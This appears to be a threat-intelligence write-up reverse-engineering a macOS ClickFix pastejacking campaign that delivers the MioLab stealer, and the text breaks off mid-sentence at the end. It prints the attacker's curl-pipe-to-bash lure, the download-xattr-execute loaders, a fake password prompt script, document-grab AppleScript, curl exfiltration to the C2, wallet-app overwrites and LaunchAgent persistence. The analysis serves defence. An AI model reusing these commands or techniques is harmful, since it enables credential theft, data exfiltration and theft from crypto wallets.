# Reverse-Engineering a macOS "ClickFix" Pastejacking Payload

*Investigation date: 2026-06-16. All analysis was performed statically in an isolated
Google Cloud sandbox VM (Linux). The third-stage Mach-O is a macOS binary and was
**never executed** — every finding below comes from downloading artifacts to disk and
inspecting them, not from running them. IPs/URLs are defanged (`hxxp`, `[.]`) for safe
publishing.*

---

## TL;DR

A Google Sites page (`sites.google[.]com/view/29125/help/meet-troubleshoot-audio`)
masquerades as a **"Google Meet — Troubleshoot Audio"** help article. It whole-page-embeds
an attacker-controlled site (`audiotroubleshooting[.]xyz`) that runs a **ClickFix /
pastejacking** lure: it gets the victim to copy a "fix" command and paste it into Terminal.

The command is a classic **comment-decoy one-liner**: the only thing that executes is a
`curl | bash` that pulls a tiny loader, which downloads an **ad-hoc-signed macOS
infostealer**, strips the Gatekeeper quarantine flag with `xattr -c`, and runs it.

The stealer is a C++ Mach-O (x86_64 + arm64) that the author literally signed with the
identifier **`macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89`**. It is heavily
anti-analysis (almost no plaintext strings; its config is encrypted). Its import surface shows
the AMOS-class capability set: CommonCrypto (Chromium credential decryption), `popen`/`system`
shelling (AppleScript password phishing + `curl` exfil), `fork`/`setsid` backgrounding, and
recursive filesystem harvesting.

**The configuration encryption was fully cracked** (emulated under Unicorn, then the algorithm
lifted directly): the config is protected by a homemade **rolling-XOR** (8-byte key from the blob
header, rotated 1 bit per byte). Decrypting it yields the live **exfil C2
`http://196.251.107[.]171:3000`** (+ Cloudflare-fronted `fewfwfwfwfwf[.]info`), the **fake macOS
password prompt** it shows to steal the login password, a decoy "your Mac doesn't support this app"
error, and the document types it grabs (`pdf`/`txt`/`rtf`).

The staging host (`209.99.191[.]32`) has an **open directory listing** that exposed the whole
campaign: two loader scripts and **two stealer builds** (`Dezuboh`, `Fanave`). Decrypting both
configs proves they are **identical except for the embedded name** — a builder/MaaS stamping a
per-sample name into one fixed stub.

**Family confirmed: MioLab (aka "Nova"), a macOS stealer Malware-as-a-Service.** The live C2 is a
Russian-language **"MioLab Access"** operator panel (with team APIs + 2FA). And by continuing the
emulation, the **entire on-host playbook was recovered command-for-command**: hide Terminal →
`system_profiler` recon → loop an `osascript` **fake password prompt** validated with
`dscl . -authonly` → AppleScript **document grab** (pdf/txt/rtf, ≤256 MB) → `ditto` zip →
**`curl` exfil to `/api/reports/upload`** (revealing `user_id=134`, `build_tag=Dezuboh`) →
**crypto-wallet hijack** (downloads trojanized **Ledger Live / Trezor Suite** bundles and
`ditto`-overwrites them into `/Applications`) → drops a hidden **`.agnt`** second-stage agent with
**`com.hlpr.agent` LaunchAgent persistence** → forces **Do-Not-Disturb** → shows a decoy
"unsupported" error.

**The three second-stage payloads were retrieved and reverse-engineered too** (see *Stage-2
payloads*): `.agnt` is a **C2-tasked RAT** — an interactive `/bin/zsh -i` **TCP reverse shell**
(`socket→connect→fork→dup2→execve`) plus a **clipboard crypto-clipper** (`NSPasteboard`
swap), from the *same builder* (`macos-agent-…`, where the `…` decodes to `"UUID"`+the binary's own
UUID). The **trojanized Ledger Live** is a re-signed clone whose only change is a one-line
`app-update.yml` repointing the auto-updater to `miov2…[.]online` (seed theft delegated to a
malicious update). The **trojanized Trezor Suite** is an unsigned source-rebuild substitution. And
the binary's 3DES/`CCCrypt` routine turned out to be the **Apple Keychain DB-key unwrap** (using the
phished login password) that decrypts each browser's "Safe Storage" key for offline credential
theft — alongside in-process C++ harvesting of Chromium/Gecko browsers, 5+ wallet extensions,
desktop wallets, Telegram, Keychain and Apple Notes.

---

## The kill chain at a glance

```
[1] Google Sites lure page  ──embeds──►  audiotroubleshooting[.]xyz (ClickFix UI, now offline)
        │  "Copy & paste this into Terminal to fix your audio"
        ▼
[2] Clipboard payload (pastejacking):
        /bin/bash -c "$(curl -fsSL hxxp://209.99.191[.]32/troubleshoot)"  # <decoy audio commands>
        ▼
[3] Stage-2 loader  (GET /troubleshoot, 107 bytes):
        cd $TMPDIR && curl -O hxxp://209.99.191[.]32/Dezuboh
                   && xattr -c ./Dezuboh && chmod +x ./Dezuboh && ./Dezuboh
        ▼
[4] Stage-3 stealer  (Dezuboh, 706 KB fat Mach-O, ad-hoc "macos-stealer-v2")
        → password phishing + browser/keychain/wallet theft + curl exfil
```

Parallel chain on the same server: `GET /Biyete` (103 B) → downloads/runs `Fanave` (733 KB).

---

## Stage 1 — The lure (Google Sites + "whole page embed")

![The fake "Google Meet — Troubleshoot Audio" lure page as rendered to the victim](images/fig1-lure-google-meet.png)
*Figure 1 — The rendered "Google Meet / troubleshoot audio" lure the victim sees.*

The landing page is a real Google Sites site, which lends it `sites.google.com` TLS and
reputation. The page itself contains almost no visible content in its HTML; instead it uses
a Google Sites **"Whole page embed"** gadget pointed at the attacker's domain:

```html
<div jsname="jkaScf" data-url="https://audiotroubleshooting[.]xyz/"
     jscontroller="N0NZx" class="w536ob" aria-label="Whole page embed ...">
```

Mechanics worth noting for defenders:

- The embed renders inside Google's sandbox iframe host
  (`<id>-atari-embeds.googleusercontent.com/embeds/<hash>/inner-frame-minified.html`). The
  author's HTML/JS is injected into that sandbox at runtime via `gapi.rpc`
  (`updateUserHtmlFrame`), so **the malicious UI never appears in the Sites page source** —
  it is served from `audiotroubleshooting[.]xyz`.
- `audiotroubleshooting[.]xyz` is a **Cloudflare-fronted Next.js app** (origin hidden;
  resolves to `172.67.160[.]44`, `104.21.9[.]137`). At the time of *programmatic* analysis every
  path returned `404` — the front end had been decommissioned while the C2 still served payloads —
  so the live HTML wasn't retrievable by curl; the rendered lure in **Figure 1** is a captured
  screenshot of the page.
- This Sites-embeds-a-foreign-page pattern is a recurring abuse primitive: free hosting +
  trusted parent domain + attacker-controlled child frame that can be swapped/taken down
  independently of the lure URL.

The on-page lure text uses the usual ClickFix framing (the page JSON still contains
`copy` / `paste` / `Robot` tokens). The user is told they need to "fix" their Meet audio by
copying a command and pasting it into Terminal.

---

## Stage 2 — The pasted command (the comment-decoy trick)

This is the string placed on the victim's clipboard / shown as the "fix":

```
/bin/bash -c "$(curl -fsSL hxxp://209.99.191[.]32/troubleshoot)" # sudo killall coreaudiod system_profiler SPAudioDataType osascript -e "set volume output volume 100" open "x-apple.systempreferences:com.apple.preference.sound"
```

It splits cleanly at the `#`:

**What actually runs (everything before `#`):**

```bash
/bin/bash -c "$(curl -fsSL hxxp://209.99.191[.]32/troubleshoot)"
```

`curl -fsSL` silently downloads the stage-2 script; `$(...)` substitutes its body; `bash -c`
executes it. Nothing is written to disk at this step and nothing is echoed (`-s` silent,
`-f` fail-quietly).

**What is *decoy* (everything after `#` — a shell comment, never executed):**

```bash
sudo killall coreaudiod                                  # "restart CoreAudio"
system_profiler SPAudioDataType                          # "list audio devices"
osascript -e "set volume output volume 100"              # "max the volume"
open "x-apple.systempreferences:com.apple.preference.sound"  # "open Sound settings"
```

Why this is clever:

1. **It looks like a legitimate audio-troubleshooting one-liner.** Every decoy token is a
   real, plausible macOS audio command (`coreaudiod`, `system_profiler SPAudioDataType`,
   `osascript` volume, opening Sound preferences). A cautious user who skims the *end* of the
   line sees innocuous "fix audio" commands.
2. **The `#` neutralises the decoy.** Those commands never run; they are pure camouflage.
3. **The dangerous part is short and front-loaded**, easy to miss in a long pasted line.
4. **It implicitly fingerprints macOS** — the decoy commands (`coreaudiod`,
   `SPAudioDataType`, `x-apple.systempreferences`, `osascript`) are macOS-only, matching the
   Mach-O payload. (Real-world ClickFix kits typically branch on `navigator.platform` and
   serve a different command to Windows/Linux visitors.)

---

## Stage 3a — The loaders (`/troubleshoot` and `/Biyete`)

`GET /troubleshoot` (107 bytes, served as `ASCII text, no line terminators`):

```bash
cd $TMPDIR && curl -O hxxp://209.99.191[.]32/Dezuboh && xattr -c ./Dezuboh && chmod +x ./Dezuboh && ./Dezuboh
```

The sibling `GET /Biyete` (103 bytes) is identical except for the binary name:

```bash
cd $TMPDIR && curl -O hxxp://209.99.191[.]32/Fanave && xattr -c ./Fanave && chmod +x ./Fanave && ./Fanave
```

Line-by-line:

| Step | Command | Purpose |
|------|---------|---------|
| 1 | `cd $TMPDIR` | Stage in the per-user temp dir (writable, low-visibility, auto-cleaned). |
| 2 | `curl -O http://…/Dezuboh` | Download the Mach-O over **plain HTTP** (no TLS, no cert). |
| 3 | **`xattr -c ./Dezuboh`** | **Clear ALL extended attributes — specifically `com.apple.quarantine`.** |
| 4 | `chmod +x ./Dezuboh` | Make it executable. |
| 5 | `./Dezuboh` | Run it. |

**Step 3 is the crux.** Files written by `curl` normally don't get a quarantine xattr, but
the kit runs `xattr -c` defensively to guarantee Gatekeeper won't evaluate the binary on
first launch. This matters because the payload is only **ad-hoc signed** (see below) — with
a quarantine flag present, Gatekeeper would block an ad-hoc/unnotarised binary outright.
Stripping the attribute sidesteps the prompt entirely. This `download → xattr -c → chmod +x
→ run` sequence is a documented AMOS-class ClickFix signature.

---

## Stage 3b — The stealer binary (static analysis of `Dezuboh`)

### Mach-O identity

```
Mach-O universal (fat) binary, 2 slices:
  • x86_64  (PIE, DYLDLINK, TWOLEVEL, BINDS_TO_WEAK)
  • arm64   (PIE, …)                 ← native Apple Silicon support
Size:           723,072 bytes (706 KB)
LC_BUILD_VERSION: SDK 26.0 (macOS 26 "Tahoe"), minOS 11.5 (Big Sur)
Linker version:   1221.4
LC_UUID:        C2965308-721D-3B5C-A50A-CD490B8B848F
Linked dylibs:  /usr/lib/libc++.1.dylib, /usr/lib/libSystem.B.dylib   (nothing else)
```

Takeaways: a **recent build** (macOS 26 SDK) that still targets back to **macOS 11.5**, so it
runs on essentially every supported Mac. Universal binary → runs natively on Intel *and*
Apple Silicon. It links only the C++ runtime and libSystem — no high-level frameworks — which
is typical for a compact, self-contained C++ stealer.

### Code signature — self-incriminating and ad-hoc

Parsing the embedded `LC_CODE_SIGNATURE` SuperBlob (`0xfade0cc0`):

```
CodeDirectory: version=0x20400  flags=0x00000002  → AD-HOC (no signer, no Team ID)
identifier   = "macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89"
teamID       = (none)
```

- **`flags = 0x2` = ad-hoc.** No Apple Developer ID, no notarisation, no Team ID. This is
  *why* stage 2 needs `xattr -c`.
- The author named the signing identity **`macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89`**.
  Decomposed (per the stage-2 analysis), the builder's scheme is `macos-<role>-` + `55554944` +
  `<the binary's own arm64 LC_UUID, dashes stripped>`, and `55554944` is literally the ASCII string
  **`UUID`** in hex (`bytes.fromhex('55554944') == b'UUID'`). The second-stage agent carries the
  sibling identity `macos-agent-55554944…` — **same builder, different role.**

### Entitlements — read the entire filesystem

The signature embeds an entitlements plist (identical in both arch slices):

```xml
<key>com.apple.security.get-task-allow</key>            <true/>   <!-- debug entitlement -->
<key>com.apple.security.temporary-exception.files.absolute-path.read-only</key>
<array><string>/</string></array>                                 <!-- read access to "/" -->
<key>com.apple.security.temporary-exception.mach-lookup.global-name</key>
<array>
  <string>com.apple.testmanagerd</string>
  <string>com.apple.dt.testmanagerd.runner</string>
  <string>com.apple.coresymbolicationd</string>
</array>
```

- **`temporary-exception.files.absolute-path.read-only` = `/`** — it asks for read access to
  the **whole filesystem root**. Exactly what a stealer wants.
- **`get-task-allow = true`** — debug entitlement; lets the process be task-ported/debugged.
  A hallmark of quick ad-hoc/dev signing.
- The three `mach-lookup` names are the **stock XCTest test-runner entitlement template**.
  The author almost certainly signed ad-hoc with a boilerplate Xcode entitlements file rather
  than crafting their own — a nice fingerprint.

### Capability analysis (from the import surface)

There are **no networking syscalls** (no `socket`/`connect`/`send`, no `NSURLSession`). Yet
it imports `_popen` / `_pclose` / `_system`. Conclusion: **it shells out** — it builds command
strings at runtime and runs them via the shell (this is how it invokes `osascript`,
`system_profiler`, `sqlite3`, `security`, and `curl` for exfiltration).

Notable imports and what they imply:

| Imported symbol(s) | Capability inferred |
|---|---|
| `_CCKeyDerivationPBKDF`, `_CCCrypt` (CommonCrypto) | AES/3DES + PBKDF2. Used both for self-decryption (below) **and** for decrypting **Chromium "Safe Storage"** cookies/passwords (Chrome on macOS = AES-128 with a PBKDF2 key from a Keychain secret). |
| `_popen` / `_pclose` / `_system` | Run shell commands — `osascript` password phishing, `curl` exfil, harvesting helpers. |
| `_fork`, `_setsid` | Daemonise / detach into the background. |
| `_getpwuid`, `_getuid` | Resolve the current user and home directory. |
| libc++ `__fs::filesystem` `recursive_directory_iterator`, `__copy_file`, `__create_directories`, `__remove_all`, `__temp_directory_path` | Recursively walk the home dir, **stage stolen files into a temp folder**, then clean up. |
| `_fopen`/`_fread`/`_fwrite`/`_open`/`mmap` | Read browser DBs / wallet files; write the loot archive. |
| `std::random_device`, `/dev/urandom` (a rare plaintext string) | Generate random names — consistent with the random 6–7 char binary names (`Dezuboh`, `Fanave`, `Biyete`). |

This is the textbook AMOS-class behaviour set: prompt the user for their login password via a
fake macOS dialog (AppleScript), then sweep Keychain, browser cookies/logins/autofill, crypto
wallets, and notable files, archive them, and POST them out via `curl`.

### Anti-analysis: nearly all strings are encrypted

The `__TEXT,__cstring` section is **only 55 bytes** for a 268 KB `__text` — there are
essentially no readable strings. The few that survive are generic (`vector`, `basic_string`,
`/dev/urandom`, fopen modes). URLs, file paths, and the AppleScript phishing text are **not**
present in cleartext (`strings` finds only the Apple PropertyList DTD URL from a plist).

Two distinct crypto mechanisms are present, and they serve different purposes:

1. **Config obfuscation — a rolling-XOR** over an embedded global called
   `_g_serialized_build_info` (the object the binary calls **`build_info_t`** is constructed
   from it). This protects the malware's *own* configuration (C2, dialog text, target list).
   **This is fully cracked below — the entire config is recovered.**
2. **`CCCrypt` 3DES-CBC + `CCKeyDerivationPBKDF` (PBKDF2-HMAC-SHA1, 1000 iters, 20-byte salt,
   24-byte key)** — a *separate* routine, reached deep in `main`, that operates on a structure
   built at **runtime** (records tagged with magic `0x00800080` / `0xfade0711` that never appear
   in any static data section). Its key is derived at run time, so there is no static ciphertext to
   recover. The dynamic trace (below) shows the **network exfil is plaintext** (`ditto` zip +
   `curl` multipart POST) — so this 3DES routine is *not* the network packaging; it belongs to the
   in-memory **C++ data-collection path** (e.g. (de)obfuscating browser-stored secrets / staged
   records before they're written), which is the one part not exercised by the command-level trace.

So the secrets worth having (C2, phishing prompts, target extensions) live behind the rolling-XOR
in (1) — fully recovered below — and the *behaviour* (every command, the exfil endpoint) is
recovered by the dynamic trace. The 3DES routine is the lone remaining gap, and by construction it
has no static key/ciphertext.

See **"Cracking the configuration encryption"** below for the exact algorithm and the full
decrypted config of both samples.

---

## Campaign linkage — one builder, multiple stamped payloads

The C2 had Apache **directory indexing enabled**, exposing the staging directory:

![Apache open directory listing on the staging host showing the loaders and stealer builds](images/fig2-apache-index.png)
*Figure 2 — The staging host's open Apache directory index (`209.99.191[.]32`): both loaders and both stealer builds, all staged 2026-06-10.*

```
Index of /        (Apache/2.4.52, Ubuntu)   — all staged 2026-06-10
  Biyete         103   2026-06-10 01:44   → loader for Fanave
  Dezuboh        706K  2026-06-10 01:53   → stealer (analysed above)
  Fanave         733K  2026-06-10 01:44   → stealer (sibling)
  troubleshoot   107   2026-06-10 01:53   → loader for Dezuboh
```

Comparing the two stealer builds:

| Property | `Dezuboh` | `Fanave` |
|---|---|---|
| Size | 723,072 B | 750,400 B (**+27,328**) |
| `LC_UUID` | `C2965308-…-848F` | **`C2965308-…-848F` (identical)** |
| Signing identifier | `macos-stealer-v2-5555…eb89` | **identical** |
| Ad-hoc signed | yes | yes |
| CommonCrypto (3DES/PBKDF2) | yes | yes |
| `fork`/`popen`/`system` | yes | yes |
| Root-read entitlement (`/`) | yes | yes |
| XCTest entitlement template | yes | yes |
| `build_info_t` config | yes | yes |
| SHA-256 | `a91d954f…e508b` | `f284297b…08281` |

**Same compiled code (identical `LC_UUID` + identical signing identifier), different bytes.**
A matching `LC_UUID` means the *executable image* is the same; the difference is **patched config
data** that doesn't change the linker UUID. After cracking both configs (below) this is now
**proven**: the two samples' decrypted configs are **byte-for-byte identical except for the `name`
field** (`"Dezuboh"` vs `"Fanave"`) — same C2, same dialogs, same targets. That is the fingerprint
of a **builder / malware-as-a-service** that stamps a per-sample name into one fixed stub and ships
it under a fresh random filename (`Dezuboh`, `Fanave`, …) with a matching random loader
(`troubleshoot`, `Biyete`, …).

---

## Cracking the configuration encryption (end-to-end)

The stealer keeps its configuration — C2 endpoints, the fake-password dialog text, the file
types to grab — in an encrypted global, `_g_serialized_build_info`. Here is how it was broken,
fully reproducibly, with no macOS host.

### Step 1 — Emulate, because the decryptor is one 247 KB inlined `main`

The `CCCrypt`/`PBKDF2` call site lives ~225 KB deep inside a single gigantic `main`, and the
config object is built by `build_info_t::build_info_t(serialized_build_info_t&)`. Rather than
hand-trace it, I drove the binary under **Unicorn** (in the Linux sandbox), implementing the
imports it calls (`operator new`, `memcpy`, `getpwuid`, `CCCrypt`, `CCKeyDerivationPBKDF`, …) in
Python and letting the malware run its own logic. Two practical hurdles, both informative:

- The very first thing `main` does after daemonising (`fork`/`setsid`) is
  **`system("killall Terminal 2>/dev/null")`** — it closes the Terminal window the victim pasted
  into, so nothing looks wrong.
- Unicorn's bundled TCG can't execute 256-bit AVX, and the binary uses `vmovups %ymm` to zero/copy
  structs. Since the only YMM ops are moves, I trapped the `#UD` and emulated them in Python via
  Unicorn's YMM registers (which share state with the SSE path).

Emulation immediately surfaced the constructor that decrypts the config — which let me lift the
algorithm directly.

### Step 2 — The algorithm: a rolling-XOR keyed by its own header

`build_info_t::build_info_t` decrypts `_g_serialized_build_info` **in place**, one time, guarded by
an init flag. The global is laid out as:

```
offset 0:  uint64  key        (little-endian)      e.g. 0x248E2E4DC51184CD
offset 8:  uint32  length                          = 336
offset 12: uint32  (padding)
offset 16: byte[length]  encrypted payload
```

The decryption loop (recovered verbatim from the disassembly):

```python
def ror64(x, n=1): return ((x >> n) | (x << (64 - n))) & (2**64 - 1)

key = u64_le(global[0:8])          # the header IS the key
payload = bytearray(global[16:16+length])
for i in range(length):
    payload[i] ^= key.to_bytes(8, "little")[i & 7]   # XOR with key byte (i mod 8)
    key = ror64(key, 1)                               # rotate key right 1 bit, every byte
```

That's it — a homebrew stream cipher (8-byte key, rotated 1 bit per byte). No 3DES involved for the
config. A standalone re-implementation is shipped alongside this report as `decode_config.py`.

### Step 3 — The decrypted config (`Dezuboh`)

The plaintext is a length-prefixed record (`u32, u32, str name, list<str> c2, list<str> exts,
list<str>, str, str, str, str, flags`). Decoded:

```json
{
  "field0": 134,
  "field1": 256,
  "name": "Dezuboh",
  "c2": ["hxxps://fewfwfwfwfwf[.]info", "hxxp://196.251.107[.]171:3000"],
  "extensions": ["pdf", "txt", "rtf"],
  "unused_list": [],
  "dlg1_title": "System  Preferences",
  "dlg1_body": "You need to configure system settings before running  application.\n\nPlease enter  password.",
  "dlg2_title": "System  Preferences",
  "dlg2_body": "Your Mac does not support  application. Try reinstalling or downloading version for your  system.",
  "trailing_flags": "0101010001010000"
}
```

What each piece means for the attack:

- **`c2`** — the exfiltration endpoints. `hxxp://196.251.107[.]171:3000` is the direct origin and was
  **live at analysis time** (HTTP 200, a hardened Node/Express panel — Helmet-style CSP headers).
  `hxxps://fewfwfwfwfwf[.]info` is the same panel **fronted by Cloudflare** (it returns the identical
  CSP header set), serving as the primary/redundant endpoint.
- **`dlg1_body`** is the **fake password prompt** the stealer shows via AppleScript:
  *"You need to configure system settings before running  application. Please enter  password."* —
  this harvests the victim's macOS login password (used to unlock the Keychain).
- **`dlg2_body`** is the **decoy error** shown afterward: *"Your Mac does not support  application.
  Try reinstalling or downloading version for your  system."* — explains why "the app" never opened,
  masking the theft.
- **`extensions`** — `pdf`, `txt`, `rtf`: the document types the file-grabber sweeps from the
  victim's folders.
- The doubled spaces (`"running  application"`, `"enter  password"`) are an empty product-name
  placeholder the operator left blank in the builder for this campaign.
- `field0=134` is the exfil **`user_id`** (operator/affiliate ID) and `field1=256` is the
  **filegrabber size cap in MiB** (passed as `256*1024*1024`); `trailing_flags`
  (`01 01 01 00 01 01 00 00`) are per-feature on/off toggles (decoded in the stage-2 section).

### Step 4 — Cross-validation against `Fanave`

Applying the identical algorithm to the sibling sample `Fanave` yields a config that is **identical
except for `"name": "Fanave"`** — same C2, same dialogs, same extensions, same flags. This both
**confirms the algorithm** (it cleanly decodes a second, independent blob) and **proves the
builder/MaaS model**: one stub, one config template, a per-sample name stamped in.

> **Status:** the configuration layer is fully decrypted and verified end-to-end, and the runtime
> behaviour is recovered command-for-command (next section). The only crypto *not* reduced to
> plaintext is the in-memory 3DES routine in the C++ collection path — by design it has no static
> ciphertext and no static key (both are produced at run time from victim data), so there is nothing
> static left to "crack" there.

---

## Dynamic behavioral reconstruction (what it does on a victim)

Continuing the Unicorn emulation past the config decrypt — implementing enough of libc++
(`std::string`, `to_string`, iostreams, `std::filesystem`) and feeding canned `popen()` output
so the malware's own logic runs — let the binary **build and reveal every shell command it
issues**. It uses `system()` once and `popen()` 21+ times; there are *no* network syscalls, so
**everything (recon, phishing, theft, exfil, persistence) is done by shelling out**. The full
ordered trace (recovered, not inferred) is shipped as `behavior_commands.txt`. The chain:

**1. Hide the evidence**
```
killall Terminal 2>/dev/null            # close the window the victim pasted into
```

**2. Host recon**
```
system_profiler SPSoftwareDataType SPHardwareDataType SPDisplaysDataType 2>/dev/null
```

**3. Phish + validate the login password (loop)** — using the decrypted `dlg1_body`:
```
osascript -e 'display dialog "You need to configure system settings before running  application.\n\nPlease enter  password."
              default answer "" with icon 0 buttons {"Continue"} default button "Continue"
              with title "System  Preferences" with hidden answer'
dscl . -authonly 'victim' '<entered password>' 2>/dev/null   # re-prompt until dscl accepts it
```
The `dscl . -authonly` check means it won't stop nagging until the password is *real* — then it
has a validated macOS account password (used to unlock the login Keychain).

**4. Document theft (AppleScript "filegrabber")** — built from the config's `extensions`:
```
osascript -e 'on filegrabber(outputDirectory, extensionsList, maxFilesSize) ...
    tell application "Finder"
      set desktopFiles to every file of desktop
      set documentsFiles to every file of folder "Documents" of (path to home folder)
      set downloadsFiles to every file of folder "Downloads" of (path to home folder)
      repeat with aFile in (desktopFiles & documentsFiles & downloadsFiles)
        if (name extension of aFile) is in extensionsList then duplicate aFile ... end
    ...
  filegrabber("User Files", {"pdf", "txt", "rtf"}, 256 * 1024 * 1024)'
```
→ copies every **pdf/txt/rtf** from **Desktop, Documents, Downloads**, up to **256 MB** total,
into a staging folder. (Browser/Keychain/wallet-file collection is done in parallel by the C++
filesystem code; the document grab is the AppleScript-visible part.)

**5. Package the loot**
```
ditto -c -k --sequesterRsrc '<staging-dir>' '<staging-dir>.zip' 2>/dev/null
```

**6. Exfiltrate** — to the decrypted C2; this confirms the meaning of the config integers:
```
curl --fail -X POST https://fewfwfwfwfwf[.]info/api/reports/upload \
     -F "user_id=134" -F "build_tag=Dezuboh" -F "report_file=@<zip>" 2>/dev/null
```
So `field0 = 134` is the **operator/affiliate `user_id`** and `name = "Dezuboh"` is the
**`build_tag`** — exactly the per-build value the MioLab builder stamps in.

**7. Crypto-wallet app hijacking** *(a destructive capability invisible to static analysis)* —
for **Ledger** and **Trezor**, it downloads an attacker-built app bundle and **swaps it in over the
real app** in `/Applications`:
```
curl --fail --output 'ledger-wallet.zip' \
     'https://fewfwfwfwfwf[.]info/api/download/app-bundle?name=ledger-wallet&user_id=134&arch=x86_64'
xattr -c 'ledger-wallet.zip'            # strip quarantine
killall -9 'Ledger Live' ; killall -9 'Ledger Wallet'
ditto -x -k 'ledger-wallet.zip' /Applications   # overwrite the legit app with a trojanized one
# …identical sequence for name=trezor-suite / 'Trezor Suite'
```
The replacement apps are pulled per-victim (`user_id`, `arch`) and are designed to capture seed
phrases / drain hardware-wallet users.

**8. Second-stage agent + persistence**
```
curl --fail --output '.agnt' 'https://fewfwfwfwfwf[.]info/api/agent/download'
xattr -c '.agnt' ; chmod +x '.agnt'
defaults -currentHost write ~/Library/Preferences/ByHost/com.apple.notificationcenterui doNotDisturb -boolean true
killall NotificationCenter                       # enable Do-Not-Disturb to hide alerts
launchctl load com.hlpr.agent.plist 2>/dev/null  # LaunchAgent persistence -> runs .agnt
```

**9. Decoy close-out** — the decrypted `dlg2_body`, to explain why "the app" never opened:
```
osascript -e 'display dialog "Your Mac does not support  application. Try reinstalling or
              downloading version for your  system." with title "System  Preferences" ...'
```

That is the whole operation, recovered command-for-command: **hide → recon → phish+validate
password → grab documents → zip → exfil → hijack hardware-wallet apps → drop a persistent agent →
show a fake error.** Newly surfaced C2 endpoints: `POST /api/reports/upload`,
`GET /api/download/app-bundle`, `GET /api/agent/download` (plus the panel's `/api/login`,
`/api/verify-2fa`).

---

## Stage-2 payloads: the agent and the trojanized wallets

After the Dezuboh stealer finishes its first-stage smash-and-grab, it pulls down three
distinct second-stage artifacts: a hidden RAT (`.agnt`) and two trojanized "hardware
wallet companion" apps (Ledger Live, Trezor Suite). All three were analyzed statically
in an isolated sandbox; nothing was executed. The agent binary was additionally driven
under Unicorn emulation only.

The three payloads share one unifying tell: **ad-hoc / signature-stripped code signing**.
None of them carries a real Apple Developer-ID signature or notarization ticket, which is
normally fatal on modern macOS — but the running stealer pre-clears the quarantine
attribute (`xattr -c`) and `ditto`-overwrites the genuine apps in place, so Gatekeeper
never gets a vote.

### The `.agnt` agent — a C2-tasked RAT from the same builder

`stage2/agnt.bin` is a 330,032-byte universal Mach-O (x86_64 + arm64, both PIE),
downloaded with `filename="agent"`. It is **ad-hoc signed** on both slices
(CodeDirectory `flags=0x2`, CD v0x20400/SHA-256, empty 8-byte CMS, no Team ID) — the only
"Apple" string in the signature blob is the entitlements-plist DOCTYPE, not a certificate.

It is not a stealer; it is a **remote-access backdoor** that reads a one-byte opcode and
dispatches against a vtable of task objects, throwing `std::runtime_error("invalid task
type")` (xref `0x1000050e6`) on unknown ops. It exhibits the same obfuscation posture as
the Dezuboh stealer — an almost-empty `__cstring` (only C++ runtime literals), no cleartext
URLs/IPs/paths, and all operational strings XOR-decoded onto the stack at runtime
(`movaps`/`xorps`). Its popen command buffers are assembled from runtime registers, i.e.
the commands arrive from the C2.

**Verified capabilities:**

- **Interactive TCP reverse shell (highest confidence).** The x86_64 function
  `0x1000042aa`–`0x100004506` contains the full canonical chain in source order:
  `getaddrinfo` → `socket(SOCK_STREAM, IPPROTO_TCP)` → `connect` → `fork` → `setsid` →
  `dup2(fd,0/1/2)` → `execve`, with `kill(pid,9)`/`wait4` teardown. The XOR-obfuscated
  `execve` immediates decode (independently reproduced) to
  `execve("/bin/zsh", {"/bin/zsh","-i"}, environ)` — a textbook interactive shell with
  stdin/stdout/stderr dup'd onto the connected socket. The arm64 slice has the identical
  syscall set. Host/port arrive as task data (consistent with the known C2
  `196.251.107[.]171:3000` / `fewfwfwfwfwf[.]info`).
- **Shell-command execution** via two `popen` sites (`0x1000019aa`, `0x10000373b`) whose
  command/mode buffers are XOR-assembled from runtime registers (C2-supplied).
- **Crypto clipper.** A clipboard read + overwrite primitive: `NSPasteboard`
  `generalPasteboard` → `stringForType:` (read) → `clearContents` + `setString:forType:`
  with `NSPasteboardTypeString` (overwrite), selrefs at `__DATA,__objc_selrefs`
  `0x100016340` — the classic swap-the-copied-wallet-address attack.

**Confirmed negatives:** no keylogging (no CGEventTap/IOHIDManager/NSEvent), no screen
capture (no CGDisplay/CGWindowList), no CommonCrypto. The agent does **not** install its
own persistence — the `com.hlpr.agent` LaunchAgent is dropped by the stealer, not the
agent.

**Same-builder attribution.** The agent's signing identifier is
`macos-agent-555549449eb8e9e655a0340a9c3ccc269e59dd6c` (both slices). Dezuboh's stealer
uses `macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89`. Decomposed, both follow
the scheme `macos-<role>-` + `55554944` + `<own LC_UUID, dashes stripped>`. The shared
`55554944` prefix is literally the ASCII string **"UUID"** in hex
(`bytes.fromhex('55554944') == b'UUID'`), and the 32-hex suffix is each binary's own
arm64 LC_UUID. Combined with identical `minos 11.5 / sdk 26.0 / ld 1221.4` and identical
ad-hoc signing convention, this is strong evidence the agent and stealer are different
programs from the **same build pipeline / operator**.

**Note (impersonation):** the agent's entitlements impersonate Apple test infrastructure —
`temporary-exception.files.absolute-path.read-only = ["/"]` (read any file) plus
mach-lookup to `com.apple.testmanagerd` / `dt.testmanagerd.runner` / `coresymbolicationd`.

### The trojanized Ledger Live — a hijacked auto-update feed

`stage2/ledger-wallet.zip` is a **re-signed clone of genuine Ledger Live 2.133.0**, not a
JS-injected or binary-patched skimmer. The original Ledger SAS Developer-ID signature was
stripped and replaced with empty ad-hoc signatures on the main executable and helpers
(CodeDirectory `flags=0x2`, empty CMS, identifier `com.ledger.live`); no notarization
ticket is present. The app masquerades in Finder as "Ledger Wallet" while keeping the
bundle id `com.ledger.live`.

**The single injected component** is one 117-byte file:
`Ledger Wallet.app/Contents/Resources/app-update.yml`

```
provider: generic
url: https://miov2iaiaoubqosiqoiajwowiwjso[.]online
updaterCacheDirName: ledger-live-desktop-updater
```

A legitimate Ledger Live points this `url` at `download.live.ledger.com`. Here it is
re-pointed to the MioLab-controlled host `miov2iaiaoubqosiqoiajwowiwjso[.]online` (note the
`mio` = MioLab prefix). The genuine, unmodified `main.bundle.js` (`Ssr` function) wires the
updater IPC and then runs `autoUpdater.autoInstallOnAppQuit = true; autoUpdater.autoDownload
= true; autoUpdater.checkForUpdates()` on launch — so the app silently downloads and
installs whatever second stage the operator serves through the hijacked feed. The malicious
`app-update.yml` is sealed into the bundle's re-signature: its bytes match the
`_CodeSignature/CodeResources` entry for `Resources/app-update.yml`, proving the attacker
modified the file and then ad-hoc re-signed the bundle. (Per the verifier: CodeResources v1
